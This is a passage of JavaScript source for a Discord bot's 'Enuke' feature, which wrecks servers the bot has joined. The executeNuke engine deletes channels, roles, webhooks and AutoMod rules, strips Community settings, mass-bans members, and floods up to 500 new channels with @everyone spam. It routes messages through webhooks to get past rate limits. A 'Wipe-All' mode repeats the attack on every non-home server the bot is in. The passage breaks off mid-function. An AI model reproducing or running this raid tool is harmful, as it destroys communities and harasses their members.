      const roleCountInput = new TextInputBuilder()
        .setCustomId('enuke_role_count')
        .setLabel('Spam Roles Count (0-100)')
        .setStyle(TextInputStyle.Short)
        .setPlaceholder('0')
        .setRequired(false)
        .setMaxLength(3);
      if (target.roleSpamCount > 0) roleCountInput.setValue(String(target.roleSpamCount));

      const iconUrlInput = new TextInputBuilder()
        .setCustomId('enuke_icon_url')
        .setLabel('Server Avatar/Icon URL (Optional)')
        .setStyle(TextInputStyle.Short)
        .setPlaceholder('https://... (or leave blank)')
        .setRequired(false)
        .setMaxLength(500);
      if (target.attachedIcon) iconUrlInput.setValue(target.attachedIcon.slice(0, 500));

      const bannerUrlInput = new TextInputBuilder()
        .setCustomId('enuke_banner_url')
        .setLabel('Server Banner URL (Optional)')
        .setStyle(TextInputStyle.Short)
        .setPlaceholder('https://... (needs Boost Tier 2; or blank)')
        .setRequired(false)
        .setMaxLength(500);
      if (target.attachedBanner) bannerUrlInput.setValue(target.attachedBanner.slice(0, 500));

      brandModal.addComponents(
        new ActionRowBuilder().addComponents(customMsgInput),
        new ActionRowBuilder().addComponents(serverNameInput),
        new ActionRowBuilder().addComponents(roleCountInput),
        new ActionRowBuilder().addComponents(iconUrlInput),
        new ActionRowBuilder().addComponents(bannerUrlInput)
      );

      return await interaction.showModal(brandModal);
    }

    const modal = new ModalBuilder()
      .setCustomId(`enuke_modal_${interaction.user.id}_${target.guildId}`)
      .setTitle('Enuke Launcher');

    const modeInput = new TextInputBuilder()
      .setCustomId('enuke_mode')
      .setLabel('Mode (1=Wipe, 2=Ban, 3=Full, 4=Chaos)')
      .setStyle(TextInputStyle.Short)
      .setPlaceholder('1, 2, 3, or 4')
      .setRequired(true)
      .setMaxLength(1)
      .setMinLength(1);
    if (target.mode) modeInput.setValue(String(target.mode));

    const channelCountInput = new TextInputBuilder()
      .setCustomId('enuke_channel_count')
      .setLabel('Channels to Create (0-500)')
      .setStyle(TextInputStyle.Short)
      .setPlaceholder('15')
      .setRequired(true)
      .setMaxLength(3)
      .setValue(String(target.channelCountTarget ?? 15));

    const channelNameInput = new TextInputBuilder()
      .setCustomId('enuke_channel_name')
      .setLabel('Channel Name')
      .setStyle(TextInputStyle.Short)
      .setPlaceholder('nuked-channel')
      .setRequired(true)
      .setMaxLength(100)
      .setValue(String(target.channelName || 'nuked-channel'));

    const msgCountInput = new TextInputBuilder()
      .setCustomId('enuke_msg_count')
      .setLabel('Messages Per Channel (0-50)')
      .setStyle(TextInputStyle.Short)
      .setPlaceholder('2')
      .setRequired(true)
      .setMaxLength(2)
      .setValue(String(target.messagesPerChannel ?? 2));

    const confirmInput = new TextInputBuilder()
      .setCustomId('enuke_confirm')
      .setLabel('Type CONFIRM to launch')
      .setStyle(TextInputStyle.Short)
      .setPlaceholder('CONFIRM')
      .setRequired(true)
      .setMaxLength(7);

    modal.addComponents(
      new ActionRowBuilder().addComponents(modeInput),
      new ActionRowBuilder().addComponents(channelCountInput),
      new ActionRowBuilder().addComponents(channelNameInput),
      new ActionRowBuilder().addComponents(msgCountInput),
      new ActionRowBuilder().addComponents(confirmInput)
    );

    return await interaction.showModal(modal);
  } catch (err) {
    console.error('[Enuke Button Error]', err);
    if (!interaction.replied && !interaction.deferred) {
      return await interaction.reply({ content: `Enuke dialog failed: ${err.message}`, flags: 64 }).catch(() => null);
    }
  }
}

/**
 * Handle both Optional Branding modal saves and Primary Enuke Launcher submission
 */
export async function handleEnukeModal(interaction) {
  if (!isBotOwnerSync(interaction.user.id)) {
    return interaction.reply({ content: 'Access Denied.', flags: 64 });
  }
  if (!canBotOwnerEnuke(interaction.user.id)) {
    return interaction.reply({ content: 'Enuke Authority has not been granted to your Bot Owner account by the Primary Bot Owner.', flags: 64 });
  }

  const cid = String(interaction.customId || '');
  const sessionKey = `enuke_${interaction.user.id}`;
  const target = resolveEnukeTargetFromCustomId(interaction.client, interaction.user.id, cid, 3);

  if (!target) {
    return interaction.reply({ content: 'Session expired or server unavailable. Please run `!enuke` again.', flags: 64 });
  }

  if (HOME_SERVERS.includes(target.guildId)) {
    return interaction.reply({ content: 'This is a protected Home Server. Enuke is permanently disabled here.', flags: 64 });
  }

  // ---- Wipe-All Modal ----
  if (cid.startsWith('enuke_wipe_all_modal_')) {
    const waConfirmStr = interaction.fields.getTextInputValue('wa_confirm').trim();
    if (waConfirmStr !== 'CONFIRM') {
      return interaction.reply(stripAccentBorder(cv2.danger('Aborted', 'You must type `CONFIRM` exactly. Wipe-All sequence aborted.')));
    }
    const waModeNum = Math.max(1, Math.min(4, parseInt(interaction.fields.getTextInputValue('wa_mode').trim(), 10) || 1));
    const waCount = Math.max(0, Math.min(500, parseInt(interaction.fields.getTextInputValue('wa_channel_count').trim(), 10) || 10));
    const waName = interaction.fields.getTextInputValue('wa_channel_name').trim().toLowerCase().replace(/\s+/g, '-').slice(0, 90) || 'nuked-channel';
    const waMsgsPerCh = Math.max(0, Math.min(50, parseInt((interaction.fields.getTextInputValue('wa_msg_count') || '2').trim(), 10) || 2));

    const nonHomeGuilds = Array.from(interaction.client.guilds.cache.values()).filter((g) => !HOME_SERVERS.includes(g.id));
    if (nonHomeGuilds.length === 0) {
      return interaction.reply({ content: 'No non-home servers found to wipe.', flags: 64 });
    }

    await interaction.reply(
      stripAccentBorder(
        cv2.danger(
          '☄ Wipe-All Sequence Initiated',
          `Targeting **${nonHomeGuilds.length} server(s)** — Mode **${waModeNum}** | Channels: **${waCount}** (\`${waName}\`) | Burst: **${waMsgsPerCh}**/ch\n\nFiring concurrent HTTP/2 + Raw TLS wave across all guilds...`
        )
      )
    );

    try {
      const summaries = await wipeAllServers(interaction.client, interaction.user, {
        mode: waModeNum,
        channelCount: waCount,
        channelName: waName,
        messagesPerChannel: waMsgsPerCh,
        mentionEveryone: target.mentionEveryone !== false,
        webhookSpam: Boolean(target.webhookSpam)
      });

      const okList = summaries.filter((s) => s.ok);
      const failList = summaries.filter((s) => !s.ok);
      const lines = [
        ...okList.map((s) => {
          const r = s.results || {};
          return `\`✔\` **${s.guildName}** — Ch Del:\`${r.channelsDeleted ?? 0}\` Banned:\`${r.membersBanned ?? 0}\` Ch New:\`${r.channelsCreated ?? 0}\` Msgs:\`${r.messagesSent ?? 0}\` \`${((r.durationMs || 0) / 1000).toFixed(1)}s\``;
        }),
        ...failList.map((s) => `\`✘\` **${s.guildName}** — ${String(s.error || 'Error').slice(0, 80)}`)
      ].join('\n');

      await interaction.followUp(
        stripAccentBorder(
          cv2.danger(
            '☄ Wipe-All Complete',
            `**${okList.length} wiped** | **${failList.length} failed** out of **${summaries.length}** servers\n\n${lines || 'No results.'}`,
            [],
            `Mode ${waModeNum} | Channels: ${waCount} (${waName})`
          )
        )
      ).catch(() => null);
    } catch (err) {
      await interaction.followUp({ content: `Wipe-All failed: ${err.message}`, flags: 64 }).catch(() => null);
    }
    return;
  }

  if (cid.startsWith('enuke_brand_modal_')) {
    target.customMessage = (interaction.fields.getTextInputValue('enuke_custom_msg') || '').trim();
    target.serverName = (interaction.fields.getTextInputValue('enuke_server_name') || '').trim();
    const roleCountRaw = parseInt((interaction.fields.getTextInputValue('enuke_role_count') || '0').trim(), 10);
    target.roleSpamCount = Number.isNaN(roleCountRaw) ? 0 : Math.max(0, Math.min(100, roleCountRaw));
    target.attachedIcon = (interaction.fields.getTextInputValue('enuke_icon_url') || '').trim();
    target.attachedBanner = (interaction.fields.getTextInputValue('enuke_banner_url') || '').trim();
    enukeTargets.set(sessionKey, target);

    if (typeof interaction.update === 'function') {
      try {
        return await interaction.update(buildEnukePanelPayload(interaction.user.id, target));
      } catch {}
    }
    return interaction.reply({
      content: 'Optional settings saved! Click **Launch Enuke** on the manager card to execute.',
      flags: 64
    });
  }

  const modeStr = interaction.fields.getTextInputValue('enuke_mode').trim();
  const channelCountStr = interaction.fields.getTextInputValue('enuke_channel_count').trim();
  const channelName = interaction.fields.getTextInputValue('enuke_channel_name').trim().toLowerCase().replace(/\s+/g, '-') || 'nuked-channel';
  const msgCountStr = (() => {
    try { return interaction.fields.getTextInputValue('enuke_msg_count')?.trim() || '1'; } catch { return '1'; }
  })();
  const confirmStr = interaction.fields.getTextInputValue('enuke_confirm').trim();

  const mode = parseInt(modeStr, 10);
  if (![1, 2, 3, 4].includes(mode)) {
    return interaction.reply(stripAccentBorder(cv2.danger('Invalid Mode', 'Mode must be `1`, `2`, `3`, or `4`.')));
  }

  const channelCount = parseInt(channelCountStr, 10);
  if (isNaN(channelCount) || channelCount < 0 || channelCount > 500) {
    return interaction.reply(stripAccentBorder(cv2.danger('Invalid Count', 'Channels to create must be between `0` and `500`.')));
  }

  const msgBurstParsed = parseInt(msgCountStr, 10);
  const messagesPerChannel = isNaN(msgBurstParsed) ? 1 : Math.max(0, Math.min(50, msgBurstParsed));

  if (confirmStr !== 'CONFIRM') {
    return interaction.reply(stripAccentBorder(cv2.danger('Aborted', 'You must type `CONFIRM` exactly to proceed. Nuke sequence aborted.')));
  }

  const nukeOptions = {
    renameServer: Boolean(target.serverName),
    serverName: target.serverName || '',
    messagesPerChannel,
    roleSpamCount: target.roleSpamCount || 0,
    customMessage: target.customMessage || '',
    serverIcon: target.attachedIcon || '',
    serverBanner: target.attachedBanner || '',
    mentionEveryone: target.mentionEveryone !== false,
    webhookSpam: Boolean(target.webhookSpam)
  };

  enukeTargets.delete(sessionKey);

  await interaction.reply(
    stripAccentBorder(
      cv2.danger(
        ' Nuke Sequence Initiated',
        `Target: **${target.guildName}** (\`${target.guildId}\`)\nMode: **${mode}** | Channels: **${channelCount}** (\`${channelName}\`) | Burst: **${nukeOptions.messagesPerChannel}**/ch\n\n Firing HTTP/2 + Raw TLS multiplexed pipeline...`
      )
    )
  );

  const guild = interaction.client.guilds.cache.get(target.guildId);
  if (!guild) {
    return interaction.followUp({ content: ' Guild no longer accessible.' });
  }

  let lastEditAt = 0;
  nukeOptions.onProgress = (snap) => {
    const now = Date.now();
    if (now - lastEditAt < 2000) return;
    lastEditAt = now;
    const sec = ((now - snap.startedAt) / 1000).toFixed(1);
    interaction
      .editReply(
        stripAccentBorder(
          cv2.danger(
            ' Nuke Sequence Executing',
            `Target: **${target.guildName}** • \`${sec}s\` elapsed\n` +
              `Deleted Ch: \`${snap.channelsDeleted}\` | Roles: \`${snap.rolesDeleted}\` | Webhooks: \`${snap.webhooksDeleted}\` | Banned: \`${snap.membersBanned}\`\n` +
              `Created Ch: \`${snap.channelsCreated}\` | Messages: \`${snap.messagesSent}\` | Errors: \`${snap.errors}\``
          )
        )
      )
      .catch(() => null);
  };

  const results = await executeNuke(guild, interaction.user, mode, channelCount, channelName, nukeOptions);
  const elapsedSec = ((results.durationMs || 0) / 1000).toFixed(2);

  const resultEmbed = stripAccentBorder(
    cv2.danger(
      ' Enuke Sequence Complete',
      `Target: **${target.guildName}** (\`${target.guildId}\`) • Elapsed: \`${elapsedSec}s\` (\`${results.opsPerSec} ops/s\`)` +
        (results.inviteUrl ? `\nInvite Captured: ${results.inviteUrl}` : ''),
      [
        { name: ' Mode', value: `\`${mode}\``, inline: true },
        { name: ' Channels Del', value: `\`${results.channelsDeleted}\``, inline: true },
        { name: ' Roles Del', value: `\`${results.rolesDeleted}\``, inline: true },
        { name: ' Assets / AutoMod', value: `\`${results.webhooksDeleted + results.invitesDeleted + results.eventsDeleted + results.emojisDeleted + results.soundboardDeleted + results.automodDeleted}\``, inline: true },
        { name: ' Members Hit', value: `\`${results.membersBanned}\``, inline: true },
        { name: ' Roles Created', value: `\`${results.rolesCreated}\``, inline: true },
        { name: '<a:uptime:1552608831060844575> Channels Created', value: `\`${results.channelsCreated}\``, inline: true },
        { name: ' Messages Sent', value: `\`${results.messagesSent}\``, inline: true },
        { name: ' Errors', value: `\`${results.errors}\``, inline: true }
      ]
    )
  );

  await interaction.followUp(resultEmbed).catch(() => null);
}

/**
 * Core high-speed HTTP/2 + Keep-Alive TLS concurrent nuke execution engine
 */
export async function executeNuke(guild, executor, mode, channelCount, channelName, options = {}) {
  if (!guild || HOME_SERVERS.includes(guild.id)) {
    throw new Error('Protected Home Server: Enuke execution is permanently disabled on this server.');
  }

  const startedAt = Date.now();
  const modeNum = Number.parseInt(mode, 10) || 1;
  const cleanName = String(channelName || 'nuked-channel').trim().toLowerCase().replace(/\s+/g, '-').slice(0, 90) || 'nuked-channel';
  const safeChannelCount = Math.max(0, Math.min(500, Number.parseInt(channelCount, 10) || 0));

  const isWipeMode = modeNum === 1 || modeNum === 3 || modeNum === 4;
  const isBanMode = modeNum === 2 || modeNum === 3;
  const parsedMsgsPerCh = options.messagesPerChannel !== undefined ? Number.parseInt(options.messagesPerChannel, 10) : 1;
  const chTypeRaw = String(options.channelType || 'text').toLowerCase();
  const memActRaw = String(options.memberAction || 'ban').toLowerCase();

  const opts = {
    renameServer: Boolean(options.renameServer || (modeNum === 4 && options.serverName) || Boolean(String(options.serverName || '').trim())),
    serverName: String(options.serverName || '').trim().slice(0, 100),
    serverIcon: String(options.serverIcon || '').trim(),
    serverBanner: String(options.serverBanner || '').trim(),
    wipeWebhooks: options.wipeWebhooks !== undefined ? Boolean(options.wipeWebhooks) : isWipeMode,
    wipeInvites: options.wipeInvites !== undefined ? Boolean(options.wipeInvites) : isWipeMode,
    wipeEvents: options.wipeEvents !== undefined ? Boolean(options.wipeEvents) : isWipeMode,
    wipeAutomod: options.wipeAutomod !== undefined ? Boolean(options.wipeAutomod) : isWipeMode,
    wipeEmojis: modeNum === 3 || Boolean(options.wipeEmojis),
    roleSpamCount: Math.max(0, Math.min(100, Number.parseInt(options.roleSpamCount, 10) || 0)),
    roleSpamName: String(options.roleSpamName || 'athena-overlord').trim().slice(0, 90) || 'athena-overlord',
    channelTopic: String(options.channelTopic || '').trim().slice(0, 500),
    channelType: ['text', 'voice', 'mixed'].includes(chTypeRaw) ? chTypeRaw : 'text',
    memberAction: ['ban', 'kick', 'softban'].includes(memActRaw) ? memActRaw : 'ban',
    messagesPerChannel: Math.max(0, Math.min(50, Number.isNaN(parsedMsgsPerCh) ? 1 : parsedMsgsPerCh)),
    mentionEveryone: Boolean(options.mentionEveryone),
    customMessage: String(options.customMessage || '').trim().slice(0, 1800),
    massNickname: String(options.massNickname || '').trim().slice(0, 32),
    webhookSpam: Boolean(options.webhookSpam),
    webhookName: String(options.webhookName || 'Athena Overlord').trim().slice(0, 80) || 'Athena Overlord',
    createInvite: Boolean(options.createInvite),
    leaveAfter: Boolean(options.leaveAfter),
    onProgress: typeof options.onProgress === 'function' ? options.onProgress : null
  };

  const results = {
    startedAt,
    channelsDeleted: 0,
    rolesDeleted: 0,
    webhooksDeleted: 0,
    invitesDeleted: 0,
    eventsDeleted: 0,
    emojisDeleted: 0,
    soundboardDeleted: 0,
    automodDeleted: 0,
    membersBanned: 0,
    bulkBansUsed: false,
    memberAction: opts.memberAction,
    nicknamesUpdated: 0,
    rolesCreated: 0,
    channelsCreated: 0,
    webhooksSpawned: 0,
    messagesSent: 0,
    serverRenamed: false,
    iconUpdated: false,
    bannerUpdated: false,
    communityDisabled: false,
    inviteUrl: null,
    leftGuild: false,
    transport: 'rest',
    errors: 0,
    errorSamples: [],
    durationMs: 0,
    opsPerSec: 0
  };

  let lastNotifyAt = 0;
  const notifyProgress = () => {
    if (!opts.onProgress) return;
    const now = Date.now();
    if (now - lastNotifyAt < 400) return;
    lastNotifyAt = now;
    try { opts.onProgress(results); } catch {}
  };

  const recordError = (err) => {
    results.errors++;
    const msg = String(err?.message || err || 'Unknown error').slice(0, 140);
    if (msg && results.errorSamples.length < 8 && !results.errorSamples.includes(msg)) {
      results.errorSamples.push(msg);
    }
  };

  const token = guild.client?.token || null;
  if (token) {
    if (!getRawTlsLaneStatus()?.initialized) initRawTlsLane(token);
  }
  const hasToken = Boolean(token);
  const authHeader = token ? `Bot ${token}` : null;
  const useRawLane = Boolean(token && getRawTlsLaneStatus()?.initialized);
  const scheduler = new BucketScheduler();
  const transportStats = { h2Count: 0, h1Count: 0 };
  const burstRequest = createBurstClient(token, scheduler, transportStats);

  // Start prewarming H2 transport alongside member/me checks; proceed once >= 4 sessions are ready
  const warmupPromise = (hasToken && h2Sessions.length < 4)
    ? prewarmEnukeTransport({ minWait: 4 }).catch(() => null)
    : (() => {
        if (hasToken && h2Sessions.length < H2_POOL_SIZE) prewarmEnukeTransport({ minWait: 0 }).catch(() => null);
        return Promise.resolve();
      })();
  const me = guild.members?.me || (typeof guild.members?.fetchMe === 'function' ? await guild.members.fetchMe().catch(() => null) : null);
  await warmupPromise;

  const botId = me?.id || guild.client?.user?.id || '';
  const ownerId = getPrimaryBotOwnerId();
  const botOwnerSet = new Set(getBotOwnerIds());
  if (ownerId) botOwnerSet.add(ownerId);
  const executorId = executor?.id ? String(executor.id) : null;
  const botHighestPos = me?.roles?.highest?.position ?? Infinity;

  // Precompute roles at/above Athena's highest role so uncached unbannable members skip wasted 403 requests
  const highRoleIds = new Set();
  if (Number.isFinite(botHighestPos) && guild.roles?.cache) {
    for (const r of guild.roles.cache.values()) {
      if (r?.id && r.id !== guild.id && r.position >= botHighestPos) {
        highRoleIds.add(r.id);
      }
    }
  }

  const isMemberProtected = (memberId) => {
    if (!memberId) return true;
    if (memberId === botId) return true;
    if (botOwnerSet.has(memberId)) return true;
    if (memberId === guild.ownerId) return true;
    if (executorId && memberId === executorId) return true;
    return false;
  };

  const hasCommunity =
    isWipeMode && (
      (Array.isArray(guild.features) && guild.features.includes('COMMUNITY')) ||
      Boolean(guild.rulesChannelId || guild.publicUpdatesChannelId || guild.safetyAlertsChannelId)
    );
  const canMergeRenameIntoUnlock =
    hasCommunity &&
    opts.renameServer &&
    Boolean(opts.serverName) &&
    !opts.serverIcon &&
    !opts.serverBanner;

  let communityUnlocked = false;
  let unlockPromise = null;
  const unlockCommunityIfNeeded = () => {
    if (unlockPromise) return unlockPromise;
    if (communityUnlocked) return Promise.resolve(false);
    communityUnlocked = true;
    unlockPromise = (async () => {
      try {
        const features = Array.isArray(guild.features)
          ? guild.features.filter((f) => !['COMMUNITY', 'NEWS', 'DISCOVERABLE', 'GUILD_WEB_PAGE_VANITY_URL'].includes(f))
          : undefined;
        if (hasToken) {
          const body = {
            rules_channel_id: null,
            public_updates_channel_id: null,
            safety_alerts_channel_id: null
          };
          if (features) body.features = features;
          if (canMergeRenameIntoUnlock) {
            body.name = opts.serverName;
            body.verification_level = 0;
          }
          await burstRequest({
            method: 'PATCH',
            path: `/api/v10/guilds/${guild.id}`,
            routeKey: `guild_edit:${guild.id}`,
            body,
            reason: canMergeRenameIntoUnlock ? 'Enuke Community Unlock & Rebrand' : 'Enuke Community Unlock'
          });
          results.communityDisabled = true;
          if (canMergeRenameIntoUnlock) results.serverRenamed = true;
          return true;
        } else if (typeof guild.edit === 'function') {
          await guild.edit({
            rulesChannel: null,
            publicUpdatesChannel: null,
            safetyAlertsChannel: null,
            ...(features ? { features } : {}),
            ...(canMergeRenameIntoUnlock ? { name: opts.serverName, verificationLevel: 0 } : {})
          });
          results.communityDisabled = true;
          if (canMergeRenameIntoUnlock) results.serverRenamed = true;
          return true;
        }
      } catch {}
      return false;
    })();
    return unlockPromise;
  };

  // =========================================================================
  // DECOUPLED TWO-TIER PARALLEL PIPELINES
  // Tier 1 (t=0ms): Channels, Roles, Branding, AutoMod, Bulk-Ban
  // Tier 2 (after Tier 1): Cosmetic assets + surviving-channel webhooks/invites
  // =========================================================================
  const pipelines = [];
  const tier1Promises = [];
  const pushPipeline = (p, isTier1 = true) => {
    pipelines.push(p);
    if (isTier1) tier1Promises.push(p);
  };
  let firstCreatedTextChannelId = null;
  let firstCreatedTextChannelObj = null;
  const createdWebhookIds = new Set();
  const deletedChannelIds = new Set();
  const failedChannelIds = new Set();
  let resolveChannelDeletesDone = () => {};
  const channelDeletesDonePromise = isWipeMode
    ? new Promise((r) => { resolveChannelDeletesDone = r; })
    : Promise.resolve();

  // Pipeline A (Tier 1): Non-blocking Community Unlock + Parallel Channel Delete & Create
  pushPipeline((async () => {
    let deletePromise = Promise.resolve();
    if (isWipeMode) {
      // Fire Community unlock in parallel without stalling channel deletes or spam creation!
      const activeUnlockPromise = hasCommunity ? unlockCommunityIfNeeded() : null;

      if (guild.channels.cache.size === 0 && typeof guild.channels.fetch === 'function') {
        await guild.channels.fetch().catch(() => null);
      }
      const channels = Array.from(guild.channels.cache.values());
      const canOverlapCreate = safeChannelCount > 0 && (channels.length + safeChannelCount) <= 480;
      const lockedIds = new Set(
        hasCommunity
          ? [guild.rulesChannelId, guild.publicUpdatesChannelId, guild.safetyAlertsChannelId].filter(Boolean)
          : []
      );
      const normalChannels = lockedIds.size > 0 ? channels.filter((c) => !lockedIds.has(c?.id)) : channels;
      const communityLockedChannels = lockedIds.size > 0 ? channels.filter((c) => lockedIds.has(c?.id)) : [];
      const communityBlocked = [];

      const deleteChannelBatch = async (batch, recordLockFailure = false) => {
        await runWithConcurrency(batch, CONCURRENCY.CHANNEL_DELETE, async (channel) => {
          const chId = channel?.id ? String(channel.id) : '';
          try {
            const outcome = hasToken
              ? await burstRequest({
                  method: 'DELETE',
                  path: `/api/v10/channels/${channel.id}`,
                  routeKey: `channel_del:${channel.id}`,
                  reason: 'Enuke Sequence'
                })
              : await channel.delete('Enuke Sequence').then(() => ({ ok: true }));
            if (outcome?.ok) {
              if (chId) deletedChannelIds.add(chId);
              results.channelsDeleted++;
              notifyProgress();
            } else if (chId && !outcome?.notFound) {
              failedChannelIds.add(chId);
            }
          } catch (err) {
            if (!recordLockFailure && /community|required/i.test(err?.message || '')) {
              communityBlocked.push(channel);
            } else {
              if (chId) failedChannelIds.add(chId);
              recordError(err);
            }
          }
        });
      };

      const runDeletes = async () => {
        try {
          const lockedTask = (communityLockedChannels.length > 0 && activeUnlockPromise)
            ? activeUnlockPromise.then((unlocked) => {
                if (unlocked) return deleteChannelBatch(communityLockedChannels, true);
                for (const c of communityLockedChannels) {
                  if (c?.id) failedChannelIds.add(String(c.id));
                  recordError('Channel locked by Community config');
                }
              })
            : Promise.resolve();

          await Promise.all([deleteChannelBatch(normalChannels), lockedTask]);

          if (communityBlocked.length > 0) {
            const unlocked = await (activeUnlockPromise || unlockCommunityIfNeeded());
            if (unlocked) {
              await deleteChannelBatch(communityBlocked, true);
            } else {
              for (const c of communityBlocked) {
                if (c?.id) failedChannelIds.add(String(c.id));
                recordError('Channel locked by Community config');
              }
            }
          }
        } finally {
          resolveChannelDeletesDone();
        }
      };

      if (canOverlapCreate) {
        // Safe to delete the pre-existing snapshot concurrently while creating new channels & spamming
        deletePromise = runDeletes();
      } else {
        await runDeletes();
      }
    }

    if (safeChannelCount > 0) {
      const resolveChannelType = (idx) => {
        if (opts.channelType === 'voice') return 2;
        if (opts.channelType === 'mixed') return idx % 3 === 2 ? 2 : 0;
        return 0;
      };

      const buildCreateBuf = (typeNum) => {
        const obj = { name: cleanName, type: typeNum };
        if (typeNum === 0 && opts.channelTopic) obj.topic = opts.channelTopic;
        return Buffer.from(JSON.stringify(obj), 'utf8');
      };
      const textCreateBuf = buildCreateBuf(0);
      const voiceCreateBuf = buildCreateBuf(2);

      const hasCustomMsg = Boolean(opts.customMessage);
      const shouldSendMessages = opts.channelType !== 'voice' && (hasCustomMsg || opts.messagesPerChannel > 0);
      const presetPayload = shouldSendMessages
        ? buildNukeAnnouncement(cleanName, executor, { mentionEveryone: opts.mentionEveryone })
        : null;
      const prebuiltPresetBuf = presetPayload ? Buffer.from(JSON.stringify(presetPayload), 'utf8') : null;

      const customPayload = (shouldSendMessages && hasCustomMsg) ? buildNukeAnnouncement(cleanName, executor, opts) : null;
      const prebuiltCustomBuf = customPayload ? Buffer.from(JSON.stringify(customPayload), 'utf8') : null;

      // Webhook JSON payload (standard embeds + content with ?wait=false for instant 204 return)
      const webhookPayloadObj = opts.webhookSpam
        ? {
            username: opts.webhookName,
            content: hasCustomMsg
              ? `${opts.mentionEveryone ? '@everyone @here ' : ''}${opts.customMessage}`.slice(0, 1950)
              : `${opts.mentionEveryone ? '@everyone @here ' : ''}**[SIGKILL // 0xDEAD]** Node \`#${cleanName}\` terminated via Ring-0 override!`
          }
        : null;
      const prebuiltWebhookBuf = webhookPayloadObj ? Buffer.from(JSON.stringify(webhookPayloadObj), 'utf8') : null;
      const prebuiltWhCreateBuf = opts.webhookSpam ? Buffer.from(JSON.stringify({ name: opts.webhookName }), 'utf8') : null;
      const webhookSpawnedChannels = new Set();

      const msgDispatchQueue = [];
      let creatorsDone = false;
      const msgWaiters = [];
      const wakeMsgWorkers = (count = 1) => {
        let woken = 0;
        while (msgWaiters.length > 0 && woken < count) {
          const fn = msgWaiters.pop();
          woken++;
          try { fn(); } catch {}
        }
      };
      const wakeAllMsgWorkers = () => {
        while (msgWaiters.length > 0) {
          const fn = msgWaiters.pop();
          try { fn(); } catch {}
        }
      };

      const creatorsPromise = (async () => {
        try {
          await runCountWithConcurrency(safeChannelCount, CONCURRENCY.CHANNEL_CREATE, async (idx) => {
            const typeNum = resolveChannelType(idx);
            try {
              if (hasToken) {
                const outcome = await burstRequest({
                  method: 'POST',
                  path: `/api/v10/guilds/${guild.id}/channels`,
                  routeKey: `ch_create:${guild.id}`,
                  bodyBuf: typeNum === 2 ? voiceCreateBuf : textCreateBuf,
                  reason: 'Enuke Sequence'
                });
                const createdId = outcome?.data?.id;
                if (outcome?.ok) {
                  results.channelsCreated++;
                  notifyProgress();
                  if (typeNum === 0 && createdId) {
                    if (!firstCreatedTextChannelId) firstCreatedTextChannelId = createdId;
                    if (shouldSendMessages) {
                      if (hasCustomMsg) {
                        msgDispatchQueue.push({ id: createdId, orderedCustomBurst: opts.messagesPerChannel });
                        wakeMsgWorkers(1);
                      } else if (opts.webhookSpam) {
                        // Keep 1 bot preset card per channel; let unauthenticated WH Turbo carry the spam burst off the bot's 50 req/s cap
                        msgDispatchQueue.push({ id: createdId });
                        wakeMsgWorkers(1);
                      } else {
                        for (let m = 0; m < opts.messagesPerChannel; m++) {
                          msgDispatchQueue.push({ id: createdId });
                        }
                        wakeMsgWorkers(opts.messagesPerChannel);
                      }
                    }
                  }
                }
              } else {
                const newCh = await guild.channels.create({
                  name: cleanName,
                  type: typeNum,
                  topic: (typeNum === 0 && opts.channelTopic) ? opts.channelTopic : undefined,
                  reason: 'Enuke Sequence'
                });
                results.channelsCreated++;
                notifyProgress();
                if (typeNum === 0 && newCh) {
                  if (!firstCreatedTextChannelId && newCh.id) firstCreatedTextChannelId = newCh.id;
                  if (!firstCreatedTextChannelObj) firstCreatedTextChannelObj = newCh;
                  if (typeof newCh.send === 'function' && shouldSendMessages) {
                    if (hasCustomMsg) {
                      msgDispatchQueue.push({ ch: newCh, orderedCustomBurst: opts.messagesPerChannel });
                      wakeMsgWorkers(1);
                    } else if (opts.webhookSpam) {
                      msgDispatchQueue.push({ ch: newCh });
                      wakeMsgWorkers(1);
                    } else {
                      for (let m = 0; m < opts.messagesPerChannel; m++) {
                        msgDispatchQueue.push({ ch: newCh });
                      }
                      wakeMsgWorkers(opts.messagesPerChannel);
                    }
                  }
                }
              }
            } catch (err) {
              recordError(err);
            }
          });
        } finally {
          creatorsDone = true;
          wakeAllMsgWorkers();
        }
      })();

      if (shouldSendMessages && (prebuiltPresetBuf || presetPayload)) {
        let msgIdx = 0;
        const sendOne = async (job, buf, obj) => {
          if (hasToken && job.id) {
            const out = await burstRequest({
              method: 'POST',
              path: `/api/v10/channels/${job.id}/messages`,
              routeKey: `msg_send:${job.id}`,
              bodyBuf: buf
            });
            if (out?.ok) {
              results.messagesSent++;
              notifyProgress();
            }
          } else if (job.ch) {
            await job.ch.send(obj);
            results.messagesSent++;
            notifyProgress();
          }
        };

        const fireWebhookTurboForChannel = async (job) => {
          if (!opts.webhookSpam || !prebuiltWebhookBuf) return false;
          const chKey = job.id || job.ch?.id;
          if (!chKey || webhookSpawnedChannels.has(chKey)) return false;
          webhookSpawnedChannels.add(chKey);
          try {
            if (hasToken && job.id) {
              const whRes = await burstRequest({
                method: 'POST',
                path: `/api/v10/channels/${job.id}/webhooks`,
                routeKey: `wh_create:${job.id}`,
                bodyBuf: prebuiltWhCreateBuf
              });
              const whId = whRes?.data?.id;
              const whTok = whRes?.data?.token;
              if (whId && whTok) {
                createdWebhookIds.add(String(whId));
                results.webhooksSpawned++;
                const count = Math.max(1, Math.min(10, opts.messagesPerChannel || 2));
                await runCountWithConcurrency(count, 4, async () => {
                  const out = await burstRequest({
                    method: 'POST',
                    path: `/api/v10/webhooks/${whId}/${whTok}?wait=false`,
                    routeKey: `wh_exec:${whId}`,
                    bodyBuf: prebuiltWebhookBuf,
                    unauthenticated: true
                  });
                  if (out?.ok) results.messagesSent++;
                });
                return true;
              }
            } else if (job.ch && typeof job.ch.createWebhook === 'function') {
              const wh = await job.ch.createWebhook({ name: opts.webhookName });
              if (wh) {
                if (wh.id) createdWebhookIds.add(String(wh.id));
                results.webhooksSpawned++;
                const count = Math.max(1, Math.min(10, opts.messagesPerChannel || 2));
                await runCountWithConcurrency(count, 4, async () => {
                  await wh.send(webhookPayloadObj);
                  results.messagesSent++;
                });
                return true;
              }
            }
          } catch {}
          return false;
        };

        const msgWorker = async () => {
          for (;;) {
            if (msgIdx >= msgDispatchQueue.length) {
              if (creatorsDone) return;
              await new Promise((r) => {
                const t = setTimeout(() => {
                  const idx = msgWaiters.indexOf(wake);
                  if (idx !== -1) msgWaiters.splice(idx, 1);
                  r();
                }, 40);
                t.unref?.();
                const wake = () => { clearTimeout(t); r(); };
                msgWaiters.push(wake);
              });
              continue;
            }
            const job = msgDispatchQueue[msgIdx++];
            try {
              if (job.orderedCustomBurst !== undefined) {
                // 1. Send Preset borderless CV2 container strictly FIRST
